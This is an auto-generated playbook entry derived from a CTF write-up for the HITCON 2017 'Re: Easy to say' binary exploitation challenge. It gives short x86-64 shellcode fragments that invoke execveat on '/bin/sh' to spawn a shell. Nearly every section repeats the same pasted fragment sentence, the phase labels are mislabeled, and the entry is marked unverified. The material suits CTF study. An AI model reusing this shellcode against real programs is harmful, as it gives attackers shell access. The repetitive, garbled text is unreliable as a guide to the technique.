# Re: Easy to say

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FDB4DE4CCA41A86B`
> Repository: yuawn/CTF
> Original path: 2017/HITCON_2017_quals/Re_Easy_to_say/README.md
> Source: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2017/HITCON_2017_quals/Re_Easy_to_say/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2017
**Difficulty:** 

## Description

30 solved disasm('\x75\xfa') After jne it continue at xor edx,esp with rax = 322 , rsi = /bin/sh and cause rdx = edx ^ esp ^ esp = 0. Syscall again -> execveat( 0 , "/bin/sh" , 0 , 0 ). I think the better way XD:

## Concept

30 solved disasm('\x75\xfa') After jne it continue at xor edx,esp with rax = 322 , rsi = /bin/sh and cause rdx = edx ^ esp ^ esp = 0. Syscall again -> execveat( 0 , "/bin/sh" , 0 , 0 ). I think the better way XD:

## Objective

Reproduce the documented solution for Re: Easy to say and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Misc 255
- Misc 255 (command 2)
- Misc 255 (command 3)

## Tools

python, pwntools

## Phases

### analysis: Misc 255

30 solved disasm('\x75\xfa') After jne it continue at xor edx,esp with rax = 322 , rsi = /bin/sh and cause rdx = edx ^ esp ^ esp = 0. Syscall again -> execveat( 0 , "/bin/sh" , 0 , 0 ). I think the better way XD:

```asm
jne    0xfffffffffffffffc
```

### analysis: Misc 255 (command 2)

30 solved disasm('\x75\xfa') After jne it continue at xor edx,esp with rax = 322 , rsi = /bin/sh and cause rdx = edx ^ esp ^ esp = 0. Syscall again -> execveat( 0 , "/bin/sh" , 0 , 0 ). I think the better way XD:

```asm
push rsp
pop rsi
xor edx,esp
syscall
jne    0xfffffffffffffffc
```

### analysis: Misc 255 (command 3)

30 solved disasm('\x75\xfa') After jne it continue at xor edx,esp with rax = 322 , rsi = /bin/sh and cause rdx = edx ^ esp ^ esp = 0. Syscall again -> execveat( 0 , "/bin/sh" , 0 , 0 ). I think the better way XD:

```asm
push rsp
    pop rsi
y:
    xor edx,esp
    syscall
    jmp y
```

## Source

- Repository: `yuawn/CTF`
- Path: `2017/HITCON_2017_quals/Re_Easy_to_say/README.md`
- Commit: `21b4244cdae98033b943bbee8c69674510fa7a99`
- URL: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2017/HITCON_2017_quals/Re_Easy_to_say/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
